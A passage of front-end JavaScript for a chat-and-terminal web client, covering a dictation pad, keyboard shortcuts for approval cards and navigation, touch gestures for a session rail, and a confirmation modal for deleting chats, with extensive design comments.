  padEditTimer = setTimeout(() => {
    dictateBase = $("pad-input").value;
    dictateFinal = "";
    dictateSession = "";
    dictHold = false;
    restartDictation();
  }, PAD_EDIT_SETTLE);
}

$("pad-close").onclick = () => closeConsolePad();
$("pad-history").onclick = () => togglePadHistory();
$("pad-lang").onclick = () => toggleDictLang();
$("pad-mic").onclick = () => {
  if (dictating) {
    stopDictation();
    if (dictateTarget === "pad") return; // it was ours — the tap just stopped it
  }
  startDictation("pad");
};
$("pad-input").addEventListener("input", padManualEdit);
$("pad-input").addEventListener("keydown", (e) => {
  // Enter is a NEWLINE — the pad composes multi-line text, and a stray Return
  // must never fire a command at the terminal. Only the Send button submits.
  // Esc closes without sending.
  if (e.key === "Escape") { e.preventDefault(); closeConsolePad(); }
});
// Tap = send + Enter; hold = insert the text WITHOUT Enter, for filling in a
// prompt you still want to review in the program itself.
(() => {
  const btn = $("pad-send");
  let holdTimer = null;
  let wasHold = false;
  btn.addEventListener("pointerdown", () => {
    wasHold = false;
    holdTimer = setTimeout(() => { wasHold = true; padSend(false); showToast("inserted without Enter"); }, 550);
  });
  const cancelHold = () => clearTimeout(holdTimer);
  btn.addEventListener("pointerup", () => {
    clearTimeout(holdTimer);
    if (!wasHold) padSend(true);
  });
  btn.addEventListener("pointercancel", cancelHold);
  btn.addEventListener("pointerleave", cancelHold);
})();

function closeSheets() {
  bvEndIfOpen();   // never leave a browser running behind a dismissed sheet
  // Blur a focused sheet input before hiding it: merely hiding leaves iOS to
  // dismiss the keyboard on its own schedule, and the layout-viewport pan it
  // caused can then settle without any visualViewport event (#8).
  const active = document.activeElement;
  if (active && active.closest(".sheet, #session-rail")) active.blur();
  if (micListening) stopMic(); // don't leave the mic live after closing /mic
  stopComposerMenuTracking(); // drop the #103 viewport listeners with the menu
  closeConsoleLinkMenu(); // its scrim is its own element, so the loop below misses it
  for (const sheet of document.querySelectorAll(".sheet")) sheet.hidden = true;
  for (const menu of document.querySelectorAll(".popover-menu")) menu.hidden = true;
  closeSessionRail(); // the sessions rail is not a sheet, but Escape/backdrop close both
  $("backdrop").hidden = true;
  snapViewportSoon();
}
for (const b of document.querySelectorAll("[data-close]")) {
  b.onclick = closeSheets;
}
$("backdrop").onclick = closeSheets;

$("sessions-new").onclick = () => { act({ type: "new" }, { label: "the new chat" }); closeSessionRail(); };
// New chat is in TWO places on purpose: the rail's copy is in thumb reach but
// unreachable until you know the rail exists, and the header's is the one you
// find without being told. Same action, two discovery paths.
$("new-chip").onclick = () => requestNewChat();

// [ACTIVE-APPROVAL-CARD-START]
// Single-key shortcuts for approval-card actions, one row per distinct button.
// Keys MUST be unique (a card never binds one key to two actions) — enforced by
// tests/js/test_approval_shortcut.js, which also checks every primary verdict
// button (.approve/.deny/.trust) and the Edit toggle is covered here. Scope
// segments (.seg) and copy (.copy-chip) are deliberately left to Tab: they
// refine or duplicate the Approve verdict rather than being verdicts of their
// own, and their natural mnemonics collide (Always vs Approve).
const CARD_SHORTCUTS = [
  { key: "a", selector: "button.approve", badge: true }, // Approve / Install / Just once
  { key: "d", selector: "button.deny", badge: true },    // Deny
  { key: "t", selector: "button.trust", badge: true },   // Trust dir (read card)
  { key: "e", selector: "button.cmd-icon" },             // Edit (icon button — tooltip only)
];

// The last approval card still awaiting a verdict (its Approve button is only
// disabled once answerCard resolves it). Newest-first so stacked cards clear
// bottom-up, matching where the eye is.
function activeApprovalCard() {
  const list = [...messagesEl.querySelectorAll(".card")];
  for (let i = list.length - 1; i >= 0; i--) {
    const approve = list[i].querySelector("button.approve");
    if (approve && !approve.disabled) return list[i];
  }
  return null;
}
// [ACTIVE-APPROVAL-CARD-END]

// [NAV-CHORDS-START]
// The navigation chords (#384): what a keydown asks for, decided in one pure
// function the ONE document keydown handler below consults — there is no
// second key-handling path. The platform's primary modifier is ⌘ on macOS/iOS
// and Ctrl elsewhere, by the same detection the send tooltip uses, and the
// OTHER modifier is not accepted: on macOS Ctrl+B / Ctrl+K / Ctrl+N / Ctrl+O /
// Ctrl+P are the text field's own Emacs bindings (back a char, kill line, next
// line, open line, previous line), so a handler that took either modifier
// stole them from the composer. `CHORD_HINTS` is the same fact for the
// tooltips.
const IS_MAC = /Mac|iP(hone|ad|od)/.test(navigator.platform || navigator.userAgent || "");
const CHORD_HINTS = IS_MAC
  ? { new: "⌘⇧O", search: "⌘K", rail: "⌘B", models: "⌘⇧M", modelToggle: "⌘M", console: "⌘⇧B" }
  : { new: "Ctrl+Shift+O", search: "Ctrl+K", rail: "Ctrl+B", models: "Ctrl+Shift+M", modelToggle: "Ctrl+M", console: "Ctrl+Shift+B" };

function primaryChord(e) {
  if (e.altKey) return false;
  return IS_MAC ? Boolean(e.metaKey && !e.ctrlKey) : Boolean(e.ctrlKey && !e.metaKey);
}

// The chords are the ones the chat apps the owner already uses bind, so a hand
// that knows them lands here without being told (owner call, 2026-09-21):
// "new" = a new chat (⌘⇧O and ⌘O; ⌘N too, where the browser lets it through) ·
// "search" / "search-up" = the chat list with its search field focused (⌘K /
// ⌘⇧K); once the field has focus each further press moves the highlight a row
// down / up ([RAIL-CURSOR]) ·
// "rail" = show/hide the chat list (⌘B, the editors' sidebar toggle) ·
// "console" = show/hide the global console (⌘⇧B; closing it from inside the
// terminal is consoleChord's, in xterm's own key handler) ·
// "export" = the chat as a PDF (⌘P) · "models" = the model list, and each
// further press while it is up is one row down, as ↓ is (⌘⇧M) ·
// "model-toggle" = local ⇄ cloud, to the model last used on the other side
// (⌘M) · null = not a navigation chord. On Linux Ctrl+M is the terminal's
// carriage return, which the terminal guard below already keeps there. ⌘O used
// to be the rail toggle and ⌘⇧P its double; both went when ⌘B arrived — one
// toggle, one chord. Nothing fires while a confirmation modal is asking its
// question, or while the terminal has the keyboard — there the same keys are
// the shell's (Ctrl+K kills the line, Ctrl+P is history, Ctrl+B is tmux).
function navChord(e, { modal = false, terminal = false } = {}) {
  if (modal || terminal || !primaryChord(e)) return null;
  const key = String(e.key || "").toLowerCase();
  if (key === "n" || key === "o") return "new";
  if (key === "k") return e.shiftKey ? "search-up" : "search";
  if (key === "b") return e.shiftKey ? "console" : "rail";
  if (key === "p" && !e.shiftKey) return "export";
  if (key === "m") return e.shiftKey ? "models" : "model-toggle";
  return null;
}

// The console chord on its own, for the terminal's key handler: navChord stands
// down while the terminal has the keyboard, but this chord must still close it.
function consoleChord(e) {
  return primaryChord(e) && e.shiftKey && String(e.key || "").toLowerCase() === "b";
}
// [NAV-CHORDS-END]

// Whether the global console's terminal holds the keyboard: xterm reads keys
// through a hidden helper textarea inside the overlay.
function consoleHasFocus() {
  const active = document.activeElement;
  return Boolean(active && active.closest && active.closest("#pty-overlay"));
}

// The chat list, with its search field ready to type into — the "Search
// chats" chord. Opening the rail already focuses the field on a pointer
// device; a chord means a keyboard is present, so it focuses regardless and
// keeps whatever was typed, selected, when the list was already showing.
function searchChats() {
  if (!railIsOpen()) openSessionRail("");
  const field = $("sessions-search");
  if (!field) return;
  startRailCursor(field.value.trim());
  requestAnimationFrame(() => requestAnimationFrame(() => {
    field.focus({ preventScroll: true });
    if (typeof field.select === "function") field.select();
  }));
}

document.addEventListener("keydown", (e) => {
  // A confirmation modal is asking a question and owns Escape while it is up —
  // ahead of everything, since it can be raised over any of them, and Escape
  // must always answer "no" rather than dismiss something behind it (#202).
  // The preview sits over every other layer (it is opened FROM them), so it
  // takes Escape first — ahead even of the confirm modal, which cannot be
  // raised over it.
  if (e.key === "Escape" && closePreview()) { e.preventDefault(); return; }
  // …and the rest of what the preview answers to while it is up: ← / → turn the
  // page, Cmd/Ctrl+S saves the file. Ahead of the step screen for the same
  // reason Escape is — the arrows mean the picture, not what is behind it.
  if (previewKey(e)) { e.preventDefault(); return; }
  // The step screen sits under the preview (a frame in its page pane opens the
  // picture over it) and over everything else. Arrows move a step unless the
  // find field has focus, where they move the caret.
  if (ssIsOpen()) {
    if (e.key === "Escape") { e.preventDefault(); ssClose(); return; }
    if ((e.key === "ArrowLeft" || e.key === "ArrowRight") && document.activeElement !== $("ss-find")) {
      e.preventDefault();
      ssTape(e.key === "ArrowRight" ? 1 : -1);
      return;
    }
    if ((e.key === "ArrowUp" || e.key === "ArrowDown") && document.activeElement !== $("ss-find")) {
      e.preventDefault();
      ssScrollPage(e.key === "ArrowDown" ? 1 : -1);
      return;
    }
  }
  if (e.key === "Escape" && confirmIsOpen()) { e.preventDefault(); closeConfirm(); return; }
  // The console link menu is raised OVER the console, so Escape dismisses it
  // before Escape gets to mean anything to the terminal underneath.
  if (e.key === "Escape" && consoleLinkMenuOpen()) { e.preventDefault(); closeConsoleLinkMenu(); return; }
  // Esc leaves terminal mode / the PTY overlay first (#143); only if neither is
  // active does it fall through to dismissing an open sheet.
  if (e.key === "Escape" && escapeExit()) { e.preventDefault(); return; }
  if (e.key === "Escape" && (!$("backdrop").hidden || railIsOpen())) closeSheets();

  // Approval-card single-key actions (TUI convention): A = approve, D = deny,
  // T = trust dir, E = edit. Only while a card is pending and the user isn't
  // typing into the comment field or editing a command — clicking routes through
  // the button's own onclick so edit/scope/feedback handling stays in one place.
  // A key only acts when THIS card actually has that button, so T/E fall through
  // harmlessly on cards that lack them.
  if (!e.metaKey && !e.ctrlKey && !e.altKey && !editingNow()) {
    const sc = CARD_SHORTCUTS.find((s) => s.key === e.key.toLowerCase());
    if (sc) {
      const btn = activeApprovalCard()?.querySelector(sc.selector);
      if (btn && !btn.disabled) {
        e.preventDefault();
        btn.click();
        return;
      }
    }
  }

  // Primary navigation shortcuts (#384) — decided by navChord, acted on here.
  // New chat goes the way the header button goes (reconnect-aware).
  const chord = navChord(e, { modal: confirmIsOpen(), terminal: consoleHasFocus() });
  if (chord === "new") {
    e.preventDefault();
    requestNewChat();
    closeSheets();
    return;
  }
  if (chord === "search" || chord === "search-up") {
    e.preventDefault();
    if (document.activeElement === $("sessions-search")) stepRailCursor(chord === "search" ? 1 : -1);
    else searchChats();
    return;
  }
  if (chord === "rail") { e.preventDefault(); toggleSessionRail(); return; }
  if (chord === "export") { e.preventDefault(); exportSessionPdf(); return; }
  if (chord === "models") {
    e.preventDefault();
    if ($("model-sheet").hidden) openModelSheet("");
    else stepListRow($("model-list"), 1);
    return;
  }
  if (chord === "model-toggle") {
    e.preventDefault();
    act({ type: "toggle_model" }, { label: "the model switch" });
    return;
  }
  // The global "Quake console" (#148 follow-up). When the terminal has the
  // keyboard, xterm's own key handler closes it (consoleChord); this is the
  // OPEN path from anywhere else in the app.
  if (chord === "console") { e.preventDefault(); toggleConsole(); }
});

// Desktop only: auto-focusing on a phone would pop the keyboard over the
// content on every reconnect.
const FINE_POINTER = matchMedia("(pointer: fine)").matches;

// The keyboard send paths are otherwise invisible — the button is the only
// one a reader can see, so it names them, on the pointer that has a keyboard:
// bare Enter for a single-line draft, the chord for any draft. The tooltip is
// the only place the platform's own glyph appears; the handler accepts either
// modifier regardless of what is printed here.
if (FINE_POINTER) {
  $("send").title = IS_MAC ? "send (↩ · multi-line: ⌘↩)" : "send (Enter · multi-line: Ctrl+Enter)";
  // The navigation chords, on the buttons they duplicate (#384), in the
  // platform's own glyph. The chats button's title is written by
  // syncRailToggle, which names the chord there.
  $("console-btn").title = `console (${CHORD_HINTS.console})`;
  $("new-chip").title = `new chat (${CHORD_HINTS.new})`;
  $("sessions-new").title = `new chat (${CHORD_HINTS.new})`;
  $("model-chip").title = `switch model (${CHORD_HINTS.models} · local ⇄ cloud: ${CHORD_HINTS.modelToggle})`;
}

// Grabber: drag down to dismiss (pointer events cover touch and mouse).
for (const sheet of document.querySelectorAll(".sheet")) {
  const handle = sheet.querySelector(".grabber");
  if (!handle) continue;
  let startY = null;
  handle.addEventListener("pointerdown", (e) => {
    startY = e.clientY;
    sheet.classList.add("dragging");
    handle.setPointerCapture(e.pointerId);
  });
  handle.addEventListener("pointermove", (e) => {
    if (startY === null) return;
    const dy = Math.max(0, e.clientY - startY);
    sheet.style.transform = `translateY(${dy}px)`;
  });
  const finish = (e) => {
    if (startY === null) return;
    const dy = e.clientY - startY;
    startY = null;
    sheet.classList.remove("dragging");
    sheet.style.transform = "";
    if (dy > 80) closeSheets();
  };
  handle.addEventListener("pointerup", finish);
  handle.addEventListener("pointercancel", finish);
}

function debounce(fn, ms) {
  let timer;
  return (...args) => {
    clearTimeout(timer);
    timer = setTimeout(() => fn(...args), ms);
  };
}

// Arrow/Enter navigation for sheet result lists (same semantics as the
// TUI picker: first row is the best match, Enter takes the highlight).
// No row is pre-highlighted — a default cursor on row 0 reads as "you are
// here" (#29); Enter still takes the top match, arrows start from it.
function setActiveRow(rows, index) {
  rows.forEach((row, i) => row.classList.toggle("active", i === index));
  if (rows[index]) rows[index].scrollIntoView({ block: "nearest" });
}

// One row up (-1) or down (1), wrapping; from no highlight, down lands on the
// first row and up on the last. The arrows and the model-list chord share it.
function stepListRow(listEl, step, selector = ".row") {
  const rows = [...listEl.querySelectorAll(selector)];
  if (!rows.length) return;
  const index = rows.findIndex((row) => row.classList.contains("active"));
  const next = index < 0
    ? (step === 1 ? 0 : rows.length - 1)
    : (index + step + rows.length) % rows.length;
  setActiveRow(rows, next);
}

// [RAIL-CURSOR-START]
// The chat list's keyboard highlight, held by NAME rather than as a class on a
// row: the list is repainted whenever the roster moves (a chat starts working,
// another one's title lands), and a class would vanish with the row it was on
// in the middle of ⌘K-ing down the list. `railCursor` is the chat to highlight,
// or "first" — the top result, settled once the rows it means have arrived.
// Typing resets it (the rows are new; Enter takes the top match as it always
// has) and so does closing the list.
let railCursor = null;

function railCursorRows() {
  return [...$("sessions-list").querySelectorAll(".session-row")];
}

function applyRailCursor() {
  if (railCursor === null) return;
  const rows = railCursorRows();
  if (!rows.length) return;
  let index = rows.findIndex((row) => row.dataset.name === railCursor);
  // "first", or a chat the list does not show (a fresh chat is in no list yet):
  // the top row, so the press always lands visibly somewhere.
  if (index < 0) index = 0;
  railCursor = rows[index].dataset.name;
  setActiveRow(rows, index);
}

// The first press: with nothing typed the chat you are in, since that is where
// "one down" should be measured from; with a search, its top result. The
// helper names say "cursor" on purpose — this file is one script scope, and a
// second `railRows` silently replaced the offline list's own.
function startRailCursor(query) {
  railCursor = query ? "first" : (currentSession || "first");
  applyRailCursor();
}

function stepRailCursor(step) {
  const list = $("sessions-list");
  stepListRow(list, step, ".session-row");
  const active = list.querySelector(".session-row.active");
  if (active) railCursor = active.dataset.name;
}
// [RAIL-CURSOR-END]

function attachListNav(searchEl, listEl) {
  searchEl.addEventListener("keydown", (e) => {
    const rows = [...listEl.querySelectorAll(".row")];
    if (!rows.length) return;
    if (e.key === "ArrowDown" || e.key === "ArrowUp") {
      e.preventDefault();
      stepListRow(listEl, e.key === "ArrowDown" ? 1 : -1);
    } else if (e.key === "Enter") {
      e.preventDefault();
      const index = rows.findIndex((row) => row.classList.contains("active"));
      (index >= 0 ? rows[index] : rows[0]).click();
    }
  });
}

// wrap mode: device-local ergonomics (like the token), not session state.
// Applied here, before any replay renders, so history draws in the chosen mode.
const WRAP_KEY = "aish-wrap";
if (localStorage.getItem(WRAP_KEY) === "1") document.body.classList.add("wrap");

// Reading-text size (#118): a multiplier on the --fs CSS variable, stepped from
// the ⋯ menu's A−/A+ and persisted. The transcript REFLOWS at the new size (the
// scaled surfaces keep their width), unlike pinch-zoom which magnifies a region.
const FONT_SCALE_KEY = "aish-font-scale";
const FS_MIN = 0.8, FS_MAX = 2.0, FS_STEP = 0.1;
let fontScale = parseFloat(localStorage.getItem(FONT_SCALE_KEY));
if (!(fontScale >= FS_MIN && fontScale <= FS_MAX)) fontScale = 1;
function applyFontScale() {
  document.documentElement.style.setProperty("--fs", String(fontScale));
  const el = $("fs-state");
  if (el) el.textContent = `${Math.round(fontScale * 100)}%`;
  localStorage.setItem(FONT_SCALE_KEY, String(fontScale));
}
function stepFontScale(delta) {
  fontScale = Math.min(FS_MAX, Math.max(FS_MIN, Math.round((fontScale + delta) * 100) / 100));
  applyFontScale();
}
applyFontScale();
// stopPropagation so stepping doesn't bubble to the menu's close-on-click.
$("fs-dec").onclick = (e) => { e.stopPropagation(); stepFontScale(-FS_STEP); };
$("fs-inc").onclick = (e) => { e.stopPropagation(); stepFontScale(FS_STEP); };
// Toggling wrap reflows every monospace block, so content heights above the
// viewport change and the reader would land on different text (#21). Anchor
// on the message at the top of the viewport and put it back at the same
// on-screen offset after the reflow; a reader pinned to the tail stays there.
function topVisibleAnchor() {
  const top = messagesEl.getBoundingClientRect().top;
  for (const el of messagesEl.children) {
    const rect = el.getBoundingClientRect();
    if (rect.bottom > top) return { el, offset: rect.top - top };
  }
  return null;
}

function restoreAnchor(anchor) {
  const top = messagesEl.getBoundingClientRect().top;
  messagesEl.scrollTop += anchor.el.getBoundingClientRect().top - top - anchor.offset;
  updateScrollButton();
}

function toggleWrap() {
  const wasAtBottom = nearBottom();
  const anchor = topVisibleAnchor();
  const on = document.body.classList.toggle("wrap");
  localStorage.setItem(WRAP_KEY, on ? "1" : "0");
  syncTermWrap(on); // global overrides every command block's local wrap + button
  syncDiffWrap(on); // ...and every diff card's local wrap + button
  // Reading layout right after the class toggle forces a synchronous
  // reflow, so the restored offset is computed against final geometry.
  if (wasAtBottom) scrollToEnd(true);
  else if (anchor) restoreAnchor(anchor);
  showToast(on ? "wrap on" : "wrap off");
}

// ---- the transcript's touch behaviour ------------------------------------
// The transcript owns NO horizontal gesture any more. Chats used to be switched
// by paging the transcript sideways through a stable per-device "working set"
// (#169); both are gone. The deck bet on spatial memory in a surface that never
// showed a map — you were asked to remember an order you could not see, a wrong
// guess cost a full page transition, and nothing ever taught you the right one —
// and the deck itself was a second, per-device source of truth about which chats
// matter, which had to be reconciled against the server's real session list
// forever (seeding, idle eviction, phantom pruning, fork anchoring). Switching
// now goes through the session rail: recency-ordered, server-derived, and
// visible while you choose. See [RAILSWIPE] below and the rail's own section.
//
// What survives here was never about paging: handing focus back so a long-press
// can select transcript text, and freezing viewport settling while it does.
// `currentSession` lives with its owner, [SESSION-ENTER].
let currentLogPath = ""; // absolute JSONL log path for this session, from hello (#146)
// Where the server keeps the files it was handed, from hello (#231). A stored
// attachment says `![[cat.png]]` with no path — deliberately, since the name is
// unique there and an absolute path would be noise that also breaks whenever the
// state directory moves — so this is what makes the name loadable.
let uploadsDir = "";
// The server's own recency list, oldest→newest, delivered on every hello. It
// used to be the pager's pages; it survives as the cheapest answer to "which
// chats are worth warming" (see prefetchTargets) and as the title source for a
// rename landing on a chat that isn't on screen.
let recentSessions = [];

// Text selection must win over every other gesture: dragging selection handles
// (or the drag right after a long-press) produces the same touch stream.
function selectionActive() {
  const selection = document.getSelection();
  return Boolean(selection && !selection.isCollapsed);
}

// [TOUCH-FREEZE-START]
// iOS WebKit will not establish a text selection while an editable element
// holds focus — the console's select mode blurs its textarea for exactly this
// reason (#148) — so a long-press on an answer while composing could never
// select it. Touching the transcript therefore hands focus back (dismissing
// the keyboard, the platform chat-app convention), and the viewport settling
// that dismissal triggers is FROZEN until the finger lifts: syncKeyboardInset's
// reflow, snapViewportHome's window scroll, and scrollToEnd would each move the
// text under the still-held finger, which cancels iOS's long-press gesture —
// the very selection the blur just made possible. The settle is run at
// touchend/touchcancel, when the gesture can no longer be disturbed.
let transcriptTouchDown = false;

function beginTranscriptTouch(activeEl, target) {
  transcriptTouchDown = true;
  const editable = activeEl &&
    (activeEl.tagName === "TEXTAREA" || activeEl.tagName === "INPUT" || activeEl.isContentEditable);
  // Never blur the element being touched — an approval card's own feedback
  // field lives INSIDE the transcript, and tapping into it must keep focus.
  if (editable && !activeEl.contains(target)) activeEl.blur();
}

function endTranscriptTouch(settle) {
  if (!transcriptTouchDown) return;
  transcriptTouchDown = false;
  settle(); // whatever viewport settling the touch suppressed, run it now
}

function viewportSettleAllowed() {
  return !transcriptTouchDown;
}

// The one movement the freeze cannot suppress by inaction: the keyboard
// dismissal makes iOS animate visualViewport.offsetTop back to 0, and a fixed
// body still pinned at the OLD offset slides DOWN the screen by exactly that
// much — losing the very text the finger is holding. Riding the pan (top
// follows offsetTop, nothing else) keeps the app's box glued to the visual
// viewport, so the content under the finger stays put; the kb-open toggle,
// the height, and every scroll stay frozen until the finger lifts.
function trackViewportPan() {
  if (!window.visualViewport) return;
  if (!document.body.classList.contains("kb-open")) return;
  document.body.style.top = `${Math.max(visualViewport.offsetTop, 0)}px`;
}
// [TOUCH-FREEZE-END]

// Some transcript children scroll sideways on their own (unwrapped command
// output, code blocks, tables). A pan that STARTS inside one is theirs — this
// is the same test the old pager used, and it is why swiping the whole
// transcript is safe: the only gesture it ever stole was inside these, and
// there it stands down. They also opt into `touch-action: pan-x pan-y`, so the
// browser scrolls them natively while we do nothing.
function scrollsHorizontally(node) {
  for (; node && node !== messagesEl; node = node.parentElement) {
    if (node.scrollWidth > node.clientWidth + 1) {
      const overflow = getComputedStyle(node).overflowX;
      if (overflow === "auto" || overflow === "scroll") return true;
    }
  }
  return false;
}

const railSwipe = {
  tracking: false, claimed: false, decided: false,
  startX: 0, startY: 0, startTime: 0, dx: 0, dy: 0, width: 1,
};

messagesEl.addEventListener("touchstart", (event) => {
  railSwipe.tracking = false;
  railSwipe.claimed = false;
  railSwipe.decided = false;
  if (event.touches.length !== 1) return;
  beginTranscriptTouch(document.activeElement, event.target);
  // The rail's opening gesture lives on the WHOLE transcript, not a 24px edge.
  // An edge-only drawer is the platform default, but this app is navigated by
  // it constantly and the edge is a fiddly target one-handed; the transcript is
  // the whole screen. What made the edge tempting — horizontally scrolling
  // children — is handled by standing down inside them, exactly as the old
  // pager did on this same surface for the same reason.
  if (railIsOpen() || !$("backdrop").hidden || consoleOpen) return;
  if (document.body.classList.contains("kb-open")) return;
  if (selectionActive() || scrollsHorizontally(event.target)) return;
  const touch = event.touches[0];
  railSwipe.tracking = true;
  railSwipe.startX = touch.clientX;
  railSwipe.startY = touch.clientY;
  railSwipe.startTime = event.timeStamp;
  railSwipe.dx = 0;
  railSwipe.dy = 0;
  railSwipe.width = messagesEl.clientWidth || innerWidth;
}, { passive: true });

messagesEl.addEventListener("touchmove", (event) => {
  if (!railSwipe.tracking || railSwipe.decided) return;
  const touch = event.touches[0];
  const dx = touch.clientX - railSwipe.startX;
  const dy = touch.clientY - railSwipe.startY;
  if (!railSwipe.claimed) {
    if (Math.abs(dx) < RAIL_AXIS_AT && Math.abs(dy) < RAIL_AXIS_AT) return;
    // Vertical-dominant, or a leftward drag (there is nothing to the left of
    // this view any more): stand down for the whole gesture rather than
    // half-tracking it.
    if (dx <= 0 || Math.abs(dx) < Math.abs(dy) * 1.4) { railSwipe.decided = true; return; }
    railSwipe.claimed = true;
    beginRailDrag();
  }
  railSwipe.dx = dx;
  railSwipe.dy = dy;
  // Passive, no preventDefault: `#messages` carries `touch-action: pan-y`, so
  // the browser already refuses to scroll a horizontally-started gesture. A
  // non-passive listener here would make every scrolled frame wait on the main
  // thread — the phone's biggest scroll-jank source.
  dragRailTo(Math.max(0, Math.min(dx, railSwipe.width)) / railSwipe.width);
}, { passive: true });

function endTranscriptGesture(event) {
  // scrollToEnd is deliberately NOT part of the deferred settle: yanking to the
  // bottom now would scroll a just-made selection out of view.
  endTranscriptTouch(() => { syncKeyboardInset(); snapViewportSoon(); });
  if (!railSwipe.tracking) return;
  railSwipe.tracking = false;
  if (!railSwipe.claimed) return;
  railSwipe.claimed = false;
  endRailDrag(railSwipeOpens({
    dx: railSwipe.dx,
    dy: railSwipe.dy,
    width: railSwipe.width,
    ms: (event ? event.timeStamp : railSwipe.startTime) - railSwipe.startTime,
    keyboardUp: false,
  }));
}
messagesEl.addEventListener("touchend", (event) => endTranscriptGesture(event));
messagesEl.addEventListener("touchcancel", (event) => endTranscriptGesture(event));

// ---- a chat that no longer exists ----------------------------------------
// [FORGET-SESSION-START]
// Everything this device was holding for a chat that is gone: a warm peek, a
// stashed DOM, a roster row — AND ITS CACHED COPY, which is the one that
// decides whether the row is still on screen. The rail paints from the mirror
// (opening it is a local act now, [ROSTER]), so a chat left in the mirror is a
// chat still IN THE LIST however cleanly the server deleted it, until some
// later sync happens to prune it — and never, if it was pinned.
//
// The SEEN STAMP STAYS, deliberately. It used to be dropped here, and that is
// what turned a stale row into an alarming one: unread is `output newer than
// this device's last look`, so forgetting the look made the leftover row
// UNREAD, which put the chat you had just deleted at the TOP of the list under
// "Needs you" and counted it on the badge. Learning that a chat is gone must
// never make it more prominent — and there is nothing to reclaim by forgetting,
// the map is capped (SEEN_MAX) and session names are never reused.
async function forgetSession(name) {
  if (!name) return;
  prefetched.delete(name);
  viewCache.delete(name);
  forgetAttention(name);
  forgetPin(name); // gone is gone, pin included — entry AND any pending offer
  await offlineForget(name);
}
// [FORGET-SESSION-END]

function onSessionGone(name) {
  forgetSession(name);
  showToast("that chat no longer exists");
  // We had already left for it ([PENDING-VIEW]) — don't leave the spinner
  // promising a transcript the server has just said does not exist.
  if (awaitingPaint === name) abandonPendingView("that chat no longer exists");
}

// Every client hears this now, not just the one that asked (#204): a chat
// deleted on the laptop used to sit on the phone's list until it refreshed,
// and tapping it opened a chat that no longer existed.
async function onSessionDeleted(event) {
  rosterBaseline(event.seq);
  showToast("chat deleted");
  // Repaint only AFTER the copy is gone: the rail reads the mirror, so a
  // render racing the eviction paints the chat straight back onto the list.
  await forgetSession(event.name);
  if (railIsOpen()) renderSessionsFromCache();
}


// ---- opening the session rail by swiping the transcript ------------------
// The gesture lives on the WHOLE transcript, not a left edge. An edge-only
// drawer is the platform default and it is what this shipped as first, but this
// app is navigated between chats constantly and a 24px strip is a fiddly
// one-handed target — the complaint was immediate and correct. The thing that
// made the edge tempting is transcript children that scroll sideways
// (unwrapped command output, code blocks, tables), and the fix for those is
// the one the old swipe pager already used on this exact surface: stand down
// when the pan STARTS inside one. That is a solved problem, not a reason to
// shrink the target.
//
// The DECISION is a pure function so it can be unit-tested without a DOM; the
// wiring above only feeds it live geometry.
// [RAILSWIPE-START]
const RAIL_AXIS_AT = 12;      // px of travel before the gesture picks an axis
const RAIL_COMMIT_AT = 0.28;  // fraction of the transcript width that commits
const RAIL_FLICK_PX = 48;     // a short, fast drag commits on speed instead
const RAIL_FLICK_MS = 260;

function railSwipeOpens(g) {
  // g: { dx, dy, width, ms, keyboardUp }
  if (g.keyboardUp) return false;             // the composer owns gestures then
  if (g.dx <= 0) return false;                // leftward opens nothing
  if (Math.abs(g.dy) > g.dx * 0.8) return false;  // dominant horizontal only
  if (g.dx > (g.width || 0) * RAIL_COMMIT_AT) return true;
  return g.dx >= RAIL_FLICK_PX && g.ms <= RAIL_FLICK_MS; // flick
}
// [RAILSWIPE-END]

// sessions
$("back-chip").onclick = () => toggleSessionRail();
$("session-chip").onclick = () => openSessionMenu();
$("console-btn").onclick = () => toggleConsole(); // global Quake console (#148)

$("connbar").onclick = () => reconnect();
$("offlinebar").onclick = () => reconnect(); // same affordance, one bar (#165)
$("composer-slot").onclick = () => pasteIntoComposer();
$("input-clear").onclick = () => clearComposer();

// [CONFIRM-START]
// ONE modal for every irreversible action (#202). It replaced the two-tap
// arm-then-confirm guard everywhere it existed, for two reasons.
//
// An armed control communicates by CHANGING ITSELF, and on a phone that change
// happens under the finger covering it. The chat menu's version got away with
// it by rewriting its LABEL ("Delete chat" → "Confirm delete"); the
// transcript's delete chip is an icon, so "armed" was a 17px glyph turning red
// beneath a thumb — you tap, nothing seems to happen, you tap again, and it is
// gone. Functionally one tap.
//
// And the confirming tap landed on the SAME PIXEL as the arming one, so a
// double-tap habit or a "did that register?" retap committed the action.
//
// The modal fixes both, and adds what neither guard had: it says WHAT HAPPENS.
// A verb and a red button tell you what you are doing, never what it costs —
// that the log is unlinked, that the offline copies go too, that nothing brings
// it back. Consequences belong in the question, not in the user's memory.
//
// Shared on purpose: a second bespoke confirmation is how two dialogs end up
// disagreeing about how serious the same action is.
let confirmAction = null; // what the open modal does if confirmed

function askConfirm({ title, body, verb, cancelVerb, action }) {
  confirmAction = action;
  $("confirm-title").textContent = title;
  $("confirm-body").textContent = body;
  $("confirm-ok").textContent = verb || "Delete";
  // Reset EVERY time, never only when overridden: the modal is shared, so a
  // label left behind by one caller silently mislabels the next one's escape.
  $("confirm-cancel").textContent = cancelVerb || "Cancel";
  $("confirm-modal").hidden = false;
  $("confirm-cancel").focus(); // the resting choice takes the keyboard, never the destructive one
}

function closeConfirm() {
  // Dismissing DROPS the pending action. An irreversible thing left
  // half-committed behind a closed dialog is exactly what this replaced.
  confirmAction = null;
  $("confirm-modal").hidden = true;
}

function runConfirmed() {
  const action = confirmAction;
  closeConfirm();
  if (action) action();
}

function confirmIsOpen() {
  return !$("confirm-modal").hidden;
}

$("confirm-ok").onclick = runConfirmed;
$("confirm-cancel").onclick = closeConfirm;
// Tapping the dim area outside the card cancels — the same as Cancel, never the
// action: a dismissal is not an answer.
$("confirm-modal").onclick = (e) => {
  if (e.target === $("confirm-modal")) closeConfirm();
};

// Deleting a chat is no longer irreversible (#177), so this no longer says it
// is: the log MOVES to Recently deleted and can be restored for 30 days. The
// sentence is still a consequences sentence, because the parts that ARE lost
// now are the ones a "you can undo this" framing would hide — the copy on your
// devices goes at once, and the chat's working files with it. Overstating the
// damage would be the same defect as understating it: the modal is read once,
// and what it says has to be what happens.
// The name is captured when the question is ASKED, so an answer can never land
// on a chat the view moved to in between.
function askDeleteChat() {
  const name = currentSession;
  if (!name) return;
  // The window is the server's number ([TRASH]); a hello from a server that
  // does not state it leaves 0, and "for 0 days" would be a false promise.
  const keptFor = trashKeepDays ? ` for ${trashKeepDays} days` : "";
  askConfirm({
    title: "Delete this chat?",
    body:
      "Takes the whole conversation off the chat list and puts it in Recently " +
      `deleted, where you can restore it${keptFor}. The chat's working files ` +
